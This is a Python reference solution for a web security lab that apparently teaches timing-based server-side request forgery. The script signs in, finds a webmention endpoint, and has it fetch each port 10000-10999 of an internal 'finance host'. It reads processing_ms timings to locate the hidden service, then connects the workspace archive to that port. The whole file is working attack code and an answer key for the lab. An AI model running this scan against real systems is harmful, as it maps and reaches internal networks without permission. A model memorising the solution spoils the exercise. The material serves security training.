#!/usr/bin/env python3
"""REST-VH-02 · Only processing_ms: the reference solution (standard library only).

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

1. Sign in, create an API key and find one of the workspace's short links.
2. Open the public short-link page: its Link header announces the webmention endpoint.
3. Send a webmention whose source (a page on the exploit server) links to the short link: verified, with
   processing_ms. Then one whose source is a closed port on the finance host: rejected after a few ms.
4. Send one webmention per port 10000-10999 of the finance host and read processing_ms: the link archive waits about
   a second before it answers, every other port refuses at once.
5. Connect the workspace's link archive on that port (PATCH /api/v2/workspace {"archive": {"port": …}}).
6. Wait until the dashboard shows the lab solved. Exit 0 when solved, 1 when the attempt was refused.

The finance host is the unlisted host of BAS-03 (${CORP_NET}.187; --host overrides it).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor

LAB = "rest-vh-02-webmention-timing"
PORTS = range(10000, 11000)
CSRF = re.compile(r'<meta\s+name="csrf-token"\s+content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"')


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Client:
    def __init__(self, base: str, cookies: bool = True):
        self.base = base.rstrip("/")
        handlers = [urllib.request.ProxyHandler({}), NoRedirect()]
        if cookies:
            handlers.append(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.opener = urllib.request.build_opener(*handlers)

    def request(self, method: str, path: str, data: bytes | None = None, headers: dict | None = None):
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers or {})
        try:
            with self.opener.open(req, timeout=60) as resp:
                return resp.status, dict(resp.headers.items()), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers.items()), exc.read().decode("utf-8", "replace")

    def csrf(self, path: str) -> str:
        _status, _headers, text = self.request("GET", path)
        m = CSRF.search(text)
        if not m:
            raise SystemExit(f"no CSRF token on {path}")
        return html.unescape(m.group(1) or m.group(2))

    def form(self, path: str, fields: dict, csrf_from: str = "/"):
        fields = dict(fields, csrf_token=self.csrf(csrf_from))
        return self.request("POST", path, urllib.parse.urlencode(fields).encode(),
                            {"Content-Type": "application/x-www-form-urlencoded"})

    def api(self, method: str, path: str, key: str, payload: dict | None = None):
        data = json.dumps(payload).encode() if payload is not None else None
        headers = {"Authorization": f"Bearer {key}", "Accept": "application/json"}
        if data is not None:
            headers["Content-Type"] = "application/json"
        status, _h, text = self.request(method, path, data, headers)
        try:
            return status, json.loads(text or "null")
        except ValueError:
            return status, {"raw": text[:200]}


def sign_in(app: Client, user: str, password: str) -> None:
    status, _h, _t = app.form("/login", {"username": user, "password": password}, csrf_from="/login")
    if status not in (302, 303):
        raise SystemExit(f"sign-in failed: HTTP {status}")


def api_key(app: Client) -> str:
    for _attempt in range(2):
        status, headers, text = app.form("/settings/api-keys", {"name": "link archive"}, csrf_from="/settings/api-keys")
        if status in (302, 303):
            _s, _h, text = app.request("GET", urllib.parse.urlsplit(headers.get("Location", "/settings/api-keys")).path)
        m = re.search(r'id="new-key">([^<]+)<', text)
        if m:
            return html.unescape(m.group(1)).strip()
        _s, _h, page = app.request("GET", "/settings/api-keys")
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):   # at the 10-key limit
            app.form(f"/settings/api-keys/{key_id}/revoke", {}, csrf_from="/settings/api-keys")
    raise SystemExit("no API key was shown")


def short_link(app: Client, key: str) -> str:
    _status, data = app.api("GET", "/api/v2/links", key)
    for link in (data or {}).get("links", []):
        _s, _h, page = app.request("GET", f"/links/{link['id']}")
        m = re.search(r"/l/([A-Za-z0-9]{4,16})", page)
        if m:
            return m.group(1)
    raise SystemExit("no short link found")


def send(anon: Client, endpoint: str, source: str, target: str) -> str:
    status, _h, text = anon.request("POST", endpoint, urllib.parse.urlencode({"source": source, "target": target}).encode(),
                                    {"Content-Type": "application/x-www-form-urlencoded"})
    if status != 202:
        raise SystemExit(f"webmention not accepted: HTTP {status} {text[:200]}")
    return json.loads(text)["status_url"]


def result(anon: Client, status_url: str, wait: float = 30) -> dict:
    deadline = time.time() + wait
    while True:
        _s, _h, text = anon.request("GET", status_url)
        data = json.loads(text)
        if data.get("status") != "queued" or time.time() > deadline:
            return data
        time.sleep(0.3)


def solved(academy: Client, wait: float) -> bool:
    deadline = time.time() + wait
    while True:
        status, _h, text = academy.request("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        if time.time() > deadline:
            return False
        time.sleep(0.5)


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    ap.add_argument("--host", default=f"{os.environ.get('CORP_NET', '172.31.93')}.187",
                    help="the unlisted finance host (BAS-03)")
    args = ap.parse_args()

    app, academy, anon = Client(args.app), Client(args.academy), Client(args.app, cookies=False)
    sign_in(app, args.user, args.password)
    key = api_key(app)
    code = short_link(app, key)
    print(f"1. signed in, created an API key; short link /l/{code}")

    _s, headers, _t = anon.request("GET", f"/l/{code}")
    link = next((v for k, v in headers.items() if k.lower() == "link"), "")
    m = re.search(r'<([^>]+)>\s*;\s*rel="?webmention"?', link)
    if not m:
        print("no webmention endpoint announced")
        return 1
    endpoint = urllib.parse.urlsplit(m.group(1)).path
    target = f"{args.app.rstrip('/')}/l/{code}"
    print(f"2. Link: {link}")

    page = f"/mention-{secrets.token_hex(4)}.html"
    academy.form("/exploit/files", {"path": page, "status": "200", "headers": "Content-Type: text/html; charset=utf-8",
                                    "body": f'<p>Our <a href="{target}">reading list</a>.</p>'}, csrf_from="/exploit")
    try:
        ok = result(anon, send(anon, endpoint, f"http://exploit.oast.test{page}", target))
    finally:
        academy.form("/exploit/files/delete", {"path": page}, csrf_from="/exploit")
    closed = result(anon, send(anon, endpoint, f"http://{args.host}:1/", target))
    print(f"3. a page that links to us: {ok.get('status')} in {ok.get('processing_ms')} ms; "
          f"a closed port: {closed.get('status')} in {closed.get('processing_ms')} ms")
    if closed.get("processing_ms") is None:
        print("blocked: the status shows no processing time")
        return 1

    with ThreadPoolExecutor(8) as pool:
        urls = list(pool.map(lambda p: (p, send(anon, endpoint, f"http://{args.host}:{p}/", target)), PORTS))
        timings = list(pool.map(lambda pu: (pu[0], result(anon, pu[1], 120).get("processing_ms") or 0), urls))
    slow = sorted(timings, key=lambda t: -t[1])[:3]
    print(f"4. slowest ports: {', '.join(f'{p} ({ms} ms)' for p, ms in slow)}")
    port, ms = slow[0]
    if ms < 700:
        print("blocked: no port stands out")
        return 1

    status, data = app.api("PATCH", "/api/v2/workspace", key, {"archive": {"port": port}})
    print(f"5. connect the link archive on {port}: HTTP {status} {json.dumps(data.get('archive') or data)[:200]}")
    if status != 200:
        return 1
    if solved(academy, 20):
        print("6. solved")
        return 0
    print("the archive connected, but the dashboard did not show the lab solved")
    return 1


if __name__ == "__main__":
    sys.exit(main())
